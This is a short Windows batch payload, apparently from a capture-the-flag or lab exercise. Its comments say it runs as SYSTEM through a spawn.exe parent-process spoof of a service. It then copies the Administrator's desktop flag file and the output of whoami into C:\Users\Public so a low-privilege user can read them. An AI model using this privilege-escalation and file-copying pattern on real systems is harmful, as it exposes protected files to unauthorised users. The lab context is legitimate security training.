@echo off
rem Executed as NT AUTHORITY\SYSTEM via spawn.exe (PPID spoof of the service).
rem The spawned child is session 0, so it has no visible console. Write output to
rem C:\Users\Public, which the testuser session can read back.
whoami > C:\Users\Public\out.txt 2>&1
type "C:\Users\Administrator\Desktop\flag.txt" > C:\Users\Public\flag.txt 2>&1
